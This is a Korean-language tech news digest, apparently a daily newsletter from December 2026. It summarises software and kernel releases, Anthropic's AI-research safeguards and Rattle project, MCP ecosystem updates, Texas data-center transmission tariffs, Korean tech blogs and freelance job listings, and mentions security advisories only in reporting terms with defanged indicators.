**다른 언어 릴리스** [사실]

- **Node.js**: 최신 **v26.15.1**(12-17)·**v27.0.0-alpha.0.4.0**(12-17) 그대로 [[60]](#ref-60) [[61]](#ref-61).
- **Spring Boot**: 최신 **4.2.1·4.1.4·4.0.11**(12-18) 그대로, 신규 없음 [[59]](#ref-59).
- **Go**: 최신 **go1.27.5·go1.26.12** 그대로 [[62]](#ref-62). **Python**: 최신 **3.16.0a3**(12-15) 그대로 [[63]](#ref-63). **Kotlin**: 최신 **2.5.0**(12-02) 그대로 [[65]](#ref-65). **Rust**: 안정 채널 빌드 날짜 **2026-11-27** 그대로 [[64]](#ref-64).

## 7. 인프라 & Linux

- **커널 안정판 12-19 대거 릴리스** [사실] [[66]](#ref-66): **stable 7.3.10**, 롱텀 **6.18.69·6.12.123·6.6.166·6.1.196** 이 2026-12-19에 나왔습니다. 메인라인은 **7.4-rc7**(12-13), 롱텀 5.15.227·5.10.276(12-01)은 그대로입니다. linux-next 최신은 **next-20261218** 입니다.
- **보안 관점**: 4번 섹션의 **CVE-2026-98432** 수정은 이미 7.2.10·6.18.56·6.12.113·6.6.159·6.1.190·5.15.223·5.10.272에 들어가 있으므로, 이번 7.3.10·롱텀 5종으로 올리면 그 수정을 포함합니다. 부팅 후 `uname -r`로 실제 커널이 바뀌었는지 확인해야 합니다 [[38]](#ref-38).
- **Docker Engine v29.10.2**(12-10) [[67]](#ref-67), **containerd v2.4.3**(12-03) [[68]](#ref-68), **OpenTofu 1.13.12**(12-17) [[69]](#ref-69), **Terraform v1.17.3**(12-02) [[70]](#ref-70) 그대로. **CNCF 블로그**도 최신 글이 12-18 Istio PQC 업데이트라 신규 없습니다 [[71]](#ref-71).
- [추론] 토요일에 커널 안정판·롱텀이 한꺼번에 나오는 것은 예정된 안정 릴리스 리듬이지만, 이번 주말은 **"TCP IP 옵션 UAF의 방어가 MPTCP 플래그가 아니라 커널 버전·재부팅이다"** 라는 점이 실무 체크리스트를 바꿉니다. 재부팅 없이 패치된 서버가 안전하다고 가정하지 말아야 합니다.

## 8. [특집] Anthropic의 같은 주 두 발표 — "AI가 AI 연구를 못 하게 막고", "AI가 쓴 코드는 증명으로 검증한다"

12-17 Rattle 공개와 12-18 AI 연구 가드레일 공지가 같은 주에 나왔고, 12-19 현지 보도·반발이 몰렸습니다. 두 발표는 겉으로 반대 방향처럼 보이지만 **"모델이 점점 더 많이 혼자 코드를 쓰고 연구를 한다"** 는 전제를 공유합니다.

**① AI 연구 가드레일 — 무엇을 막나** [사실] [[72]](#ref-72)

| | 내용 |
| --- | --- |
| 차단 대상 | **다음 Opus 모델부터** LLM **사전학습 데이터·토크나이저·모델 아키텍처·옵티마이저·스케일링** 연구. 모든 모델 크기 |
| 차단하지 않는 것 | LLM이 아닌 모델의 코딩·ML 작업(금융·추천·사기 탐지 등). 당장은 대부분의 RL·커널 작업 |
| 방식 | **보이는 차단 + 폴백**: 막히면 앱에서는 자동으로 이전 Claude 모델로 폴백, API 개발자는 옵트인 |
| 적용 범위 | **모든 사용자 기본**. 요청자 신원을 알 수 없는 경우가 많고, 계산 승수(compute multiplier)가 빠르게 퍼져서 |
| 훈련 변경 | Fable 5.2부터 공개 모델의 **사전학습 방법·아키텍처·커널 개선 능력을 낮추도록** 훈련 자체를 변경(요청별 트리거 아님) |
| 내부 연구 모델 | **예외**(자체적으로 위험을 관리·테스트·감속할 수 있다는 이유) |
| 자체 안전 조치 | 다음 대형 사전학습 실행을 모델 가중치 보안·정렬 개선을 위해 **최소 6주 연기**, 새 프론티어 모델의 능력 연구 사용 전 **14일 대기** 시험, 외부 평가자에게 직원 수준 접근 제공 |
| 법 | 이런 조치는 자발적이며, 모든 프론티어 개발자에 적용되는 법(60~90일 대기, 정부의 훈련·출시 차단 권한)을 지지 |

- **왜**: 알고리즘 개선(계산 승수)은 칩과 달리 **아이디어**라 한 번 퍼지면 회수할 수 없습니다. "인간이 1년 걸리던 승수를 최신 모델이 몇 시간에 찾을 수 있다"는 전제입니다. Anthropic은 세 위험으로 ① 위험한 모델의 확산 ② 통제를 앞지르는 진보(재귀적 자기 개선) ③ 중국의 추격을 들었습니다. "미국 랩이 최고 중국 모델보다 앞선 기간은 보통 6~12개월"이라고 씁니다.
- **과거 실수 인정**: 6월에 사용자에게 알리지 않고 응답을 약화하는 세이프가드를 넣었던 일을 "잘못된 선택"이라고 인정했습니다.
- **반발**(12-19): "금요일에 발표했다"([[75]]), "안전을 위한 제한인가 경쟁자 발목 잡기인가"([[73]]), "내부 연구 모델은 예외"라는 형평성 지적([[77]]), "1984 같다"는 반응([[74]]), 오픈 연구 생태계 위험을 논하는 분석([[76]])이 쏟아졌습니다. CNBC·Reuters도 12-19 보도했습니다 [[10]].
- [추론] 실무 관점에서 가장 중요한 줄은 **"API 개발자는 옵트인"** 과 **"훈련 변경은 요청별 트리거가 아니다"** 입니다. 차단은 눈에 보이고 이전 모델로 폴백되지만, 훈련 변경으로 인한 LLM 연구 능력 저하는 기능 목록에 뜨지 않습니다. 사내에서 모델로 커널·학습 파이프라인을 개선하는 팀은 어떤 요청이 차단되는지 먼저 측정해야 합니다.

**② Rattle — 무엇을 증명하나** [사실] [[53]](#ref-53) [[55]](#ref-55)

- **"코드를 읽지 말고 증명하라"**: 함수에 `requires`·`ensures` 계약(AnTT)을 달면 컴파일러가 MIR 위 증명 의무를 만들고, 검증된 백엔드가 MIR→x86-64 Linux ELF로 내려가며 원래 의미를 보존했음을 증명합니다. 실패한 증명은 빌드를 막습니다(`--unproved`·Bazel로 끌 수 있음).
- **데모의 상한**: 검증된 zlib 3개 구현은 약 500줄 명세를 공유하고 AVX-512 인라인 asm까지 증명했으며, 예비 벤치(AMD EPYC 9R45 Zen 5, 보류 파일 42개)에서 libdeflate보다 약 1.5배 빠른 파일 전체 해제를 보였습니다. 다만 스트리밍·사전 사전(preset dictionary) 미지원이라 일반 zlib과의 비교는 제한적입니다.
- **한계**: 연구 프리뷰, 유지보수 안 함, 기여 안 받음, 보안 감사 없음. 프론트엔드는 미증명, AnTT·Rust 툴체인 의존, x86·Linux 모델 밖은 모름. 외부 링크가 있으면 MIR까지만 검증되고, 자원 고갈·타이밍 사이드채널은 증명하지 못합니다.
- **열린 버그**: 12-18~19 올라온 파서 버그 이슈 5건(#53, #92~#95)이 열려 있습니다. 3자 감사는 "증명이 문법 명세(`Grammar.antt`)를 따름을 보일 뿐, 그 명세가 개발자 의도와 맞다는 보장은 아니다"라고 짚었습니다 [[56]](#ref-56).

**③ 두 발표를 나란히 보면** [추론]

| | 연구 가드레일 | Rattle |
| --- | --- | --- |
| 상대 | **사람·외부 연구자**가 Claude로 LLM 연구하는 것 | **AI가 쓴 코드**의 정확성 |
| 수단 | 차단·폴백·훈련 변경(능력 제한) | 형식 증명(정확성 보장) |
| 신뢰의 비대칭 | 자사 내부 연구 모델은 제한 없음 | 자사 컴파일러 프론트엔드·AnTT는 신뢰(미증명) |
| 지금 상태 | 다음 Opus부터 적용 예정 | 연구 프리뷰, 유지보수·감사 없음 |

- 두 발표 모두 "프론티어 연구의 문턱이 모델 덕에 낮아지면 통제가 어렵다"는 문제의식에서 나왔지만, **검증을 자사 밖(고객이 쓰는 Claude)에만 빡빡하게 적용하고 자사 내부 연구에는 예외**를 둔 구조는 12-19 반발의 핵심입니다. Rattle도 "증명의 신뢰 기반(TCB)"이 아직 AnTT·Rust 툴체인·프론트엔드에 열려 있어, 지금은 "AI가 쓴 코드를 검증하는 표준"이라기보다 **연구 방향의 제안**으로 읽는 편이 정확합니다.

## 9. AI Safety & Alignment

**Anthropic — "Expanding our safeguards on AI research"(12-18)** [사실] [[72]](#ref-72) [[10]](#ref-10)

- **내용**: 8번 특집에서 상세히 다뤘습니다. 다음 Opus 모델부터 LLM 사전학습 연구(사전학습 데이터·토크나이저·아키텍처·옵티마이저·스케일링)를 **모든 사용자 기본으로 차단**하고, 막히면 이전 모델로 자동 폴백합니다. Fable 5.2부터는 공개 모델이 LLM 연구 개발을 개선하지 못하도록 **훈련 자체를 변경**했고, 내부 연구 모델은 제한하지 않습니다.
- **수치·일정**: 다음 대형 사전학습 실행을 **최소 6주 연기**(모델 가중치 보안·정렬 개선 목적), 새 프론티어 모델을 능력 연구에 쓰기 전 **14일 대기** 시험, 외부 평가자에게 직원 수준 접근. 법으로는 **60~90일 대기**와 정부의 훈련·출시 차단 권한을 지지합니다. "미국 랩이 최고 중국 모델보다 앞선 기간은 보통 6~12개월"이라고 적었습니다.
- **반응(12-19)**: TechCrunch는 "안전 제한인지 경쟁자 발목 잡기인지"를 물었고 [[73]](#ref-73), The Information은 연구자·스타트업·투자자의 불만을 전했습니다 [[75]](#ref-75). Business Insider는 "1984 같다"는 등 반발을 보도했고 [[74]](#ref-74), Interconnects(Nathan Lambert)는 "AI 지식이 사회적 위험이라고 전제하고, AI가 끝에 더 가깝다고 가정한다"고 비판했습니다 [[76]](#ref-76). The Decoder는 내부 연구 랩은 예외로 둔 점을 지적했습니다 [[77]](#ref-77).

**그날의 다른 AI Safety 소식** [2차 보도]

- The Decoder는 전 OpenAI·Anthropic 연구자들이 선서 진술서에서 경쟁 압력 속 안전 기준을 약화했다고 주장했고, 미국 4개 주 법무장관이 독립 안전 검토를 요구하고 있다고 보도했습니다(12-19) [[78]](#ref-78). [원문 진술서 미확인]
- 이번 기간 AI 안전 주제의 새 1차 문서는 위 Anthropic 글과 Rattle이 사실상 전부이고, OpenAI·Google·Meta의 12-19 신규 안전 발표는 확인하지 못했습니다 [사실·부재/미확인].

## 10. MCP 생태계

- **MCP Python SDK v2.4.0(12-18 23:33 UTC) — OAuth 클라이언트·Skills·확장 API** [사실] [[79]](#ref-79):
  - **`mcp.client.oauth`**: `Client(auth=...)`에 `BrowserAuth`(CLI·데스크톱), `OAuthApp`(멀티유저 웹), `ClientCredentialsAuth`(서비스), `BearerAuth`(기존 토큰)를 넘기는 내장 OAuth 클라이언트. 토큰 저장(`FileOAuthStore`·커스텀 `OAuthStore`), 브라우저 로그인, 토큰 갱신, scope step-up 포함. 기존 `OAuthClientProvider`는 deprecated.
  - **Agent Skills 확장(SEP-2640, 잠정)**: `mcp[skills]` 설치 후 디스크·`SkillDefinition`에서 스킬을 서빙하고, `SkillsClientExtension`은 받은 파일 크기·SHA-256을 검증합니다.
  - **확장 지점(SEP-3371, 잠정)·미들웨어**: `Method`로 커스텀 JSON-RPC 요청을 정의하고 `Extension`으로 미들웨어·lifespan 후크를 붙입니다. 클라이언트 `middleware=[...]`로 나가는 호출을 검사·수정·거부하고, 서버는 `MethodMiddleware`·`OutgoingMiddleware`로 메서드별 후크(`on_call_tool` 등)를 겁니다.
  - **호환성**: **Python 3.11+ 필요, 3.15 지원, 3.10 지원 종료**(3.10은 2.3.0 유지). `OAuthToken`에 `bound_issuer`·`bound_client_id` 추가, Streamable HTTP 클라이언트의 `async with` 취소 시 세션 종료(`terminate_on_close=False`로 변경 가능), OpenTelemetry 클라이언트 Span이 `isError` 도구 결과를 `ERROR`로 표시, 새 `MCPDeprecationWarning` 3종.
- **MCP Registry v1.8.38~v1.8.41(12-18 23:43 ~ 12-19 17:58 UTC, 하루 4번)** [사실] [[83]](#ref-83) [[82]](#ref-82) [[81]](#ref-81) [[80]](#ref-80): 승격 모드가 계속 올라갑니다. v1.8.38은 서명된 레지스트리 스윕에서 호스팅 MCP 대안 검증, v1.8.39는 **호스팅 MCP 디스커버리 프리뷰**와 관리자의 검증된 파인딩 승인, v1.8.40은 명시적 스윕 승인과 깨진 패키지 보류 권고 전 웹사이트 설정 검토, v1.8.41은 **웹사이트 설정 검사 프리뷰**와 **악성코드로 알려진 웹사이트 설정 참조를 수동 검토로 격리**.
- **사양·공식 블로그**: 최신 사양은 **2026-07-28** 그대로이고, 공식 블로그 최신 글은 12-17 Swift SDK Tier 1(어제 정리)입니다 [[84]](#ref-84). 12-19 신규 글은 없습니다 [사실·부재].
- [추론] MCP 생태계의 무게중심이 **서버 구현에서 레지스트리 신뢰·심사(스윕 승인, 악성코드 참조 격리)와 SDK 인증(내장 OAuth, 스킬 해시 검증)** 으로 옮겨가는 중입니다. 어제 다룬 "MCP 서버 제공 스킬 GA"와 오늘 Python SDK의 `SkillsClientExtension` 해시 검증이 같은 방향입니다.

## 11. MLOps / 에이전트 운영

- **Ollama v0.40.25(12-19 09:09 UTC)** [사실] [[85]](#ref-85): **`muse-glimmer-1.5` 추가**(어제 Meta가 공개한 30B 로컬 모델을 Ollama에서 바로), mlxrunner에 **NemoChonk(Mistral 5) 양자화 트렁크 import**, 이동식 드래프트(하나의 검증 뒤 다음 블록 드래프트), 헤드리스 Linux에서 로그인 시 브라우저 안 열기, 컨트롤 토큰처럼 쓰인 텍스트 토크나이즈 수정, llama.cpp b13494 반영.
- **Prime Intellect의 학습 운영 수치**(12-18) [[1]](#ref-1) [사실·벤더]: INTELLECT-4 학습은 **Model Factory**(SFT·비동기 RL·평가 한 스택)에서 돌았습니다. RL은 **B200 456장에서 9.5일·1,130스텝**, 롤아웃 500만 건 이상·동시 2만 건 이상, 각 롤아웃은 Prime Sandboxes 마이크로VM(피크 6만 개 이상)에서 최대 48시간. **한 번의 RL 실행으로 세 추론 강도**(low·high·max)를 학습했습니다. 데이터는 Data Factory가 SFT 시퀀스 520만·RL 과제 약 2.14만 개를 생성. `prime-rl`·`verifiers`·`Prime Agent`는 오픈소스로 같이 공개했습니다.
- **그 밖에**: **MLflow 3.18.2**(12-17) [[86]](#ref-86)·**vLLM v0.35.0**(12-08) [[87]](#ref-87) 최신 그대로. **Databricks 블로그** 최신 12-18(Lakebase 신뢰성 글)로 신규 없음 [[88]](#ref-88). **Hugging Face 블로그**도 최신 12-18(Nemotron 3.5 Transcribe 아랍어 프롬프트)로 12-19 신규 없음 [[9]](#ref-9).
- [추론] 오늘 눈에 띄는 건 **"로컬 런타임이 새 모델을 며칠 안에 따라온다"** 는 점입니다. Meta가 12-18 Muse Glimmer 1.5를 내고 다음 날 Ollama 0.40.25에 들어왔습니다. 로컬 추론의 경쟁은 모델 품질만큼 **런타임 지원 속도**가 됩니다.

## 12. 에이전트 관측성 (로그 · 트레이스 · 메트릭)

- **Arize Phoenix v23.2.0(12-19 00:26 UTC)** [사실] [[89]](#ref-89): 웹 UI에 **Reo.dev 분석** 추가, 내장 모델 토큰 가격 갱신(#18886), 실험 이름을 JSON·CSV 다운로드 파일명에 인코딩, `arize-phoenix-evals` 5.1.1 의존성 갱신. 어제 23.1.0(보안 수정 대거)에 이은 소규모 릴리스입니다.
- **Pydantic AI v2.83.0의 관측성 변경**(12-19) [[17]](#ref-17): 가드레일 Span을 공용 텔레메트리 헬퍼로 기록하며 **판정한 가드레일 이름**을 붙이고, 에이전트 실행 Span에 실행에 쓴 **capability·toolset**을 기록합니다. `ToolOutputLimits`가 도구 결과를 줄인 경우 트레이스에 표시되고, 워크스페이스 호출은 `workspace {operation}` Span으로 남습니다.
- **Langfuse v4.101.0**(12-17) [[90]](#ref-90)·**OpenTelemetry Collector v0.167.0**(12-11) [[91]](#ref-91)·**Prometheus v3.17.0**(12-11) [[92]](#ref-92) 최신 그대로, 신규 없음.
- [추론] 관측성 제품의 기능 추가는 잠잠하지만, **에이전트 프레임워크가 스스로 트레이스에 의미를 붙이는 작업**(가드레일 판정자·도구 축약·워크스페이스 호출)이 앞단에서 진행 중입니다. 별도 계측 코드를 덜 쓰고 프레임워크 Span을 그대로 받는 방향입니다.

## 13. 그린 컴퓨팅

**텍사스 PUC — 대형부하 송전요금 규칙 의결(12-17, 12-19 보도)** [사실] [[93]](#ref-93) [[94]](#ref-94) [[95]](#ref-95)

- **Project No. 58000** 의결로 16 TAC §25.192·§25.193을 고치고 §25.252를 새로 만듭니다. 대상은 **75MW 이상** 대형부하이고 **2027-01-06 발효**(텍사스 레지스터 1-08 게재)입니다. SB 6 제6조가 정한 2026-12-31 기한을 앞당겨 의결했습니다.
- 최소 청구수요는 ① **계약 피크의 85%** ② 직전 12개월(9월 30일 종료) 최고 비동시 피크 ③ 고객의 **12CP 수요** 중 큰 값입니다. 요금은 첫 **15년·180회 월납**이며 피크가 75MW 아래로 내려가도 유지됩니다. 송전시설이 에너자이즈되면 **고객이 전력을 쓰기 전에도** 청구가 시작되고, 그 전에는 계약 피크의 85%로 청구합니다. 보증금은 월 송전요금 × 최소 청구수요 × **60**이고 연 10% 이상 움직이면 재설정합니다. 15년 전 해지 시 남은 180회 잔액을 **90일 안에** 냅니다.
- **4CP → 12CP** 로 ERCOT 송전비용 배분이 바뀝니다. 첫 12CP 보고는 2027-12-01이며 2026-10-01~2027-09-30 데이터를 씁니다. 투자회사 배전사업자들은 2027-06-01까지 12CP 소매요금을 신청해야 합니다.
- 스태프 제안은 100%·20년이었지만 위원장 Thomas Gleeson이 전날 메모에서 85%를 제안했고 위원회가 15년을 택했습니다. Gleeson은 TEBA 연구(75%·13년 또는 80%·9년이 증분 송전비용을 덮는다)와 Google·Lancium이 조사한 24개 주 46개 대형부하 요금제의 **중간값 80%** 를 인용했습니다.
- **규모**: 소비자대변국(OPUC) 인용 ERCOT 자료에 대형부하 요청이 **438,000MW를 넘고 거의 89%가 데이터센터**입니다. OPUC는 53GW 신규 부하·송전 약 370억 달러 모델에서 85% 수준이 다른 고객에게 **533억 달러**를 전가할 수 있다고 추정했습니다(100%·50년 기준 대비, 15년은 따로 모델링하지 않음). TEBA는 "새 대형부하에 다른 고객도 없는 기준을 강요한다"고 반박합니다.

**다른 주 규제기관(12-17~19)** [사실] [[94]](#ref-94) [[96]](#ref-96)

- **펜실베이니아 PUC**: 12-17 **50MW 초과** 부하가 연결에 필요한 배전·송전 비용 전부를 부담하는 수정 제안 규칙(Docket L-2025-3059032)을 의결해 공고했습니다. 5~50MW는 타당성·계통영향 연구 각 90영업일, 50MW 초과는 전체 연구 90영업일 시계를 두고, 선착순 대기열과 유틸리티 통신 지연에 대한 민사 벌금도 포함됩니다. 의견은 펜실베이니아 게시 후 90일, 답변 120일.
- **콜로라도**: Xcel Energy는 12-18 개정 요금표를 제출했고 새 스케줄은 2027-01-08 발효입니다(임계값 25MW, 15년·80% 최소 지불). 최종 문서는 아직 나오지 않았습니다 [[96]](#ref-96).

- [추론] 어제는 "요금제 의결 직전"이었고 오늘은 **의결된 숫자**가 나왔습니다. 텍사스의 85%·15년은 스태프 제안(100%·20년)보다 부드럽지만, **전력을 쓰지 않아도 청구가 시작되고 해지 잔액 90일 납부**라 데이터센터 개발자의 재무 모델에서는 사실상 확정 부채입니다. "전력 확보 없는 데이터센터 발표"를 걸러 보려면 이 숫자가 기준이 됩니다.

## 14. 국내 기업 기술 블로그

| 회사 | 제목 | 게시일 | 요약 | 링크 |
| --- | --- | --- | --- | --- |
| 토스 | 신규 글 없음. 최신: 페이퍼 제로 #2: 개발 없이 만드는 접수 화면 | 2026-12-18 | 오늘 확인한 토스 테크 최신 목록에도 새 글 없음(어제 정리 유지) | [[98]](#ref-98) |
| 카카오테크 | 신규 글 없음. 최신: 지갑 속에 남는 행사, AI 에이전트와 만든 if(kakao)26 디지털카드 | 2026-12-17 | 오늘 확인, 최신 그대로 | [[99]](#ref-99) |
| NAVER D2 | 신규 글 없음. 최신: 선제 대응 3년 차 - 네이버가 양자내성암호로 전환해 온 과정 | 2026-12-15 | 오늘 확인, 최신 그대로 | [[100]](#ref-100) |
| 우아한형제들 | 신규 글 없음. 최신: 멈추지 않는 도시를 만드는 기술, WOOWACON 2026 | 2026-12-08 | 오늘 확인, 최신 그대로 | [[101]](#ref-101) |
| 당근 | 신규 글 없음. 최신: 당근의 Inbound Traffic 안정성 향상기(HAProxy→NLB→Istio Ingress Gateway 타임아웃) | 2026-12-14 | 중간 타임아웃은 `max-reuse`로 15분→1~2건, NLB `preserve_client_ip.enabled=false`로 HAProxy gRPC 5xx 약 99% 감소. 두 번째 이슈는 계속 조사 중 | [[103]](#ref-103) [[102]](#ref-102) |

- 토스 테크 상단에 보이는 "디자인 시스템 만들던 디자이너가 3D 그래픽을 그린다면"([[97]](#ref-97))은 **2026-11-20** 글이라 신규가 아닙니다.
- LY Corporation·쿠팡·두나무 기술 블로그는 오늘 재확인하지 못했습니다 [미확인].

## 15. Java/Spring 프리랜서 공고

수집 시점은 **2026-12-20 08시 20분(KST)**, 로그인이 필요 없는 공개 목록·공고 페이지만 확인했습니다 [[104]](#ref-104). **12-19(토)에 새로 등록된 공고는 목록 첫 페이지에서 0건**입니다. 가장 최근 등록은 12-18이고, 마감 전 공고들의 지원자 수는 하루 만에 더 늘었습니다.

**신규 등록(12-19) — 없음** [사실·부재]

**등록 중 공고 — 지원자 수 변화(12-19 08:00 → 12-20 08:20 KST)**

| 제목 | 스택 | 금액·기간 | 지원자 전일→오늘 | 링크 |
| --- | --- | --- | --- | --- |
| Java/Spring Boot 기반 카드사 대내외 인터페이스 시스템 리뉴얼 | Java, Spring Boot(FEP·EAI) | 8,000,000원/월, 150일 | **4명**(전일 4명에서 그대로) | [[106]](#ref-106) |
| Java/JSP/Oracle 기반 기업 웹 시스템 운영 및 API 개발 | Java, JSP, Oracle | 5,200,000원/월, 180일 | **9 → 11명** | [[107]](#ref-107) |
| 기업 홈페이지 1년 유지보수(Java 기반·콘텐츠 수정·오류 대응) | Java(완주군, 외주) | 협의, 365일 | **138 → 154명** | [[108]](#ref-108) |
| LangChain/LangGraph 기반 제조공정 최적화 AI Agent 개발 | LangChain, LangGraph, AI/ML/Data 엔지니어 | 협의, 30일(서울 중구, 미드·경력 무관) | **5 → 9명** | [[105]](#ref-105) |
| 아이티젠 플랫폼(formde) 기반 증권사 MTS 화면 프론트엔드 개발 | formde, 프론트엔드 | 4,000,000원/월, 360일 | 5명(변화 없음) | [[109]](#ref-109) |
| AI 솔루션·SaaS 기반 영상 제작사 신사업 PM | B2B SaaS·AI 솔루션 | 5,000,000원/월, 90일 | 6명(변화 없음) | [[110]](#ref-110) |

- **오늘 눈에 띄는 것:**
  - **신규 0건인 토요일**입니다. 목록에 새로 보이는 항목은 없고, 12-18 등록 **AI Agent 제조공정 과제가 5 → 9명**으로 늘었습니다. 완주군 Java 유지보수는 **138 → 154명**(2일 전 60명에서 2.5배 이상)으로 계속 불어나 외주·원격·협의 단가 공고로의 쏠림이 이어집니다 [추론].
  - **Java/Spring 신규 공고는 없었고**, 카드사 Java/Spring Boot 공고(8.0M·150일, 2027-01-04 시작)는 4명으로 멈췄습니다. 지원자 수가 적은 편이라 **FEP·EAI 금융 인터페이스 경험**과 **1월 4일 착수 가능 여부**가 여전히 실질 필터입니다(공고 직군 표기가 QA 엔지니어·테크 리드이니 상세에서 역할 확인) [[106]](#ref-106).
  - 그 밖에 12-16 등록 Python 금융권 ML·DL(8.0M·360일) 4명 [[111]](#ref-111), 11-19 등록 Python/Oracle 카드사 ML 파이프라인 마이그레이션(90일·협의) 10명 [[112]](#ref-112). 12-17 등록 공고들의 마감은 12-31, 12-18 LangChain 과제 마감은 2027-01-01입니다.
- 지원자 수·마감은 **조회 시점 기준**이며 목록 화면 값입니다. 지원 전에 원문에서 다시 확인하세요.
- **목록 첫 페이지만 읽을 수 있었습니다.** 같은 날 등록된 공고가 더 있을 수 있고, 12-16 이전 공고는 아래로 밀려 일부만 확인했습니다 [미확인].
- 프리모아·이랜서는 이번에도 검증 가능한 개별 공고 페이지를 확보하지 못했습니다 [미확인].

---

## 사실 · 추론 · 미확인 정리

- **[사실]**
  - Anthropic "Expanding our safeguards on AI research"(12-18): 다음 Opus부터 LLM 사전학습 데이터·토크나이저·아키텍처·옵티마이저·스케일링 연구를 모든 사용자 기본 차단, 보이는 차단·이전 모델 자동 폴백(API 개발자 옵트인), Fable 5.2부터 훈련 변경(요청별 트리거 아님), 내부 연구 모델 예외, 다음 대형 사전학습 최소 6주 연기, 새 프론티어 모델 능력 연구 전 14일 대기 시험, 외부 평가자 직원 수준 접근, 60~90일 대기 법 지지, 6월 비공개 세이프가드 실수 인정, 미국 랩과 중국 최고 모델 격차 6~12개월
  - Anthropic Rattle: Rust 유사 의존 타입 언어, AnTT 증명 보조기, x86-64 Linux 실행 파일 바이트까지 증명, Apache-2.0, 저장소 생성 12-17 15:10 UTC, star 20,687·fork 1,434·공개 이슈 144건(12-20), 연구 프리뷰·유지보수/기여 안 함·감사 없음, 프론트엔드 미증명, AnTT·Rust 툴체인 의존, zlib 3구현·500줄 스펙·AVX-512 asm 증명·예비 벤치 약 1.5배(libdeflate 대비)·Zen 5 42파일, 열린 파서 버그 이슈 #53·#92~#95
  - Prime Intellect INTELLECT-4(12-18): MoE 284B/13B, DeepSeek-V4-Flash-Base, MIT, 1M 컨텍스트, MXFP8/BF16, low·high·max, Prime Agent RLM, Model Factory(RL 1,130스텝·9.5일·B200 456장·롤아웃 5M+·동시 20,000+·마이크로VM 피크 6만+), SFT 520만·RL 과제 약 2.14만, DeepSWE max 38.0→56.6·low 토큰 33% 절감, 벤치마크 DeepSWE 58.0·SWE-sweep 2.35·ProgramBench 16.5·Terminal-Bench 2.1 81.0 [벤더 주장]
  - Meta Muse Interests(12-18): 관심사·쇼핑 취향 요약 공유 커넥터, 새 사용자 기본 켜짐, 광고 개인화는 2027-03-31 이후, 대부분 지역
  - ConnectWise CVE-2026-155756: CVSS 9.8, CWE-337, R1Soft·Continuity Server Backup Agent, TCP 1167, 수정 Backup Manager 6.18.8.275·에이전트 Linux 6.18.8.275·Windows 6.18.8.274, Continuity NOC 푸시, Critical·Priority 1, 악용 확인 없음, KEV 미등재
  - Linux CVE-2026-98432: IPv4 TCP IP 옵션 UAF, 커널 4.4부터, CVSS 9.8, Project Zero Jann Horn RSS+IP 단편화 실험(커널 7.2.9·KASAN·200ms 지연·BCM5762), 첫 수정 5.10.272·5.15.223·6.1.190·6.6.159·6.12.113·6.18.56·7.2.10(메인라인 7.3), Ubuntu·Debian 수정판, 재부팅 필요, Red Hat nftables 완화(부분)
  - GitHub 가짜 수정 캠페인(12-19 BleepingComputer): Codex #69311·Claude Code #118635 등, 36계정·45저장소·댓글 50건, PowerShell 한 줄·syslog[.]sbs·135.126.63[.]96·runtime.exe(WinObj 사칭), Claude Code 이슈 작성자 실행 정황, 일부 댓글 잔존
  - 가짜 Meta Muse iOS 앱 5개(12-19 THN): App Store 심사 통과 후 원격 설정으로 Meta 로그인 세션 탈취, 2FA 우회 아님(로그인 후 세션 탈취), 앱 철수, 베트남어 관리자 피싱 서비스
  - CISA KEV: catalogVersion 2026.12.18·count 1,861·dateReleased 12-18 19:46 UTC, 12-19 신규 0건, 12-17 추가 3건(Barracuda CVE-2026-151754·Drupal CVE-2026-154269·PingAM CVE-2026-133146) 마감 12-20
  - 1Password 확장 사이드채널(12-18 보도), Konami 최대 224만 계정(12-19), Quest Diagnostics 245만 명(12-18)
  - Kubernetes v1.38.0 최신·GKE 12-16 최신(12-17~19 항목 없음), K8s 블로그 12-18 볼륨 파일 소유자 UID Beta(AtomicWriteVolumeUserFields 기본 활성, configMap·secret·downwardAPI·projected, defaultUser·user 우선순위, KEP-5936)
  - CSP 12-19~20 신규 없음(AWS 최신 12-18 22:43 GMT·Azure 최신 12-18 18:22 UTC·GCP 최신 12-18), GCP 12-18 Apigee DecisionCallout(AI Decision) 프리뷰·OpenAPI 3.1 업로드 검증·Apigee 1-18-0-apigee-13·hybrid v1.17.8
  - Agno v3.3.5(Decision Models: Jev·PerplexityDecisions·GeminiDecisions·OpenAIDecisions, Noul/Predicate·Choice·Score, Agent output_schema 일괄 응답, OSManager decision_model Slack 트리아지, AgentOS MCP Tasks·elicitation), Pydantic AI v2.83.0(가드레일 Span·capability/toolset 기록·ToolOutputLimits 표시·workspace Span·Gemini 4 system_input·Hatchet durable AskUser 등), CrewAI 1.15.54(기본 설치 import 수정), Claude Agent SDK Python v0.2.200·TS v0.3.353, Codex 알파만·claude-code v2.1.353 최신, ADK Python v1.40.0·LangGraph 1.3.5·OpenAI Agents SDK v0.28.0 최신, GitHub/Claude Changelog 최신 12-18
  - MCP Python SDK v2.4.0(내장 OAuth 클라이언트 mcp.client.oauth, SEP-2640 Agent Skills 잠정·SkillsClientExtension SHA-256 검증, SEP-3371 확장 지점·미들웨어, Python 3.11+·3.10 종료, OAuthToken bound_issuer·bound_client_id, OTel isError ERROR 표시), MCP Registry v1.8.38~41(호스팅 MCP 디스커버리 프리뷰·스윕 승인·웹사이트 설정 검사 프리뷰·악성코드 참조 수동 검토), MCP 사양 2026-07-28·블로그 최신 12-17
  - 커널 7.3.10·6.18.69·6.12.123·6.6.166·6.1.196(12-19), 메인라인 7.4-rc7(12-13), linux-next next-20261218, Docker 29.10.2·containerd 2.4.3·OpenTofu 1.13.12·Terraform 1.17.3 최신, CNCF 최신 12-18
  - Node v26.15.1·v27.0.0-alpha.0.4.0, Spring Boot 4.2.1·4.1.4·4.0.11, Go 1.27.5·1.26.12, Python 3.16.0a3(12-15), Kotlin 2.5.0(12-02), Rust stable 빌드 2026-11-27 그대로
  - Ollama v0.40.25(muse-glimmer-1.5·NemoChonk(Mistral 5) MLX import·llama.cpp b13494), MLflow 3.18.2·vLLM 0.35.0·Databricks 최신 12-18·HF 블로그 최신 12-18
  - Arize Phoenix v23.2.0(Reo.dev 분석·모델 단가 갱신·실험 파일명 인코딩·evals 5.1.1), Langfuse v4.101.0·OTel Collector 0.167.0·Prometheus 3.17.0 최신
  - 텍사스 PUC Project 58000 의결(12-17, 75MW 이상, 85%·180회·15년·12CP·보증금 ×60·2027-01-06 발효, OPUC ERCOT 438,000MW+ 요청·약 89% 데이터센터, OPUC 533억 달러 추정), 펜실베이니아 PUC 50MW 초과 연결비 부담 제안 공고(12-17), 콜로라도 Xcel 12-18 요금표 제출·2027-01-08 발효
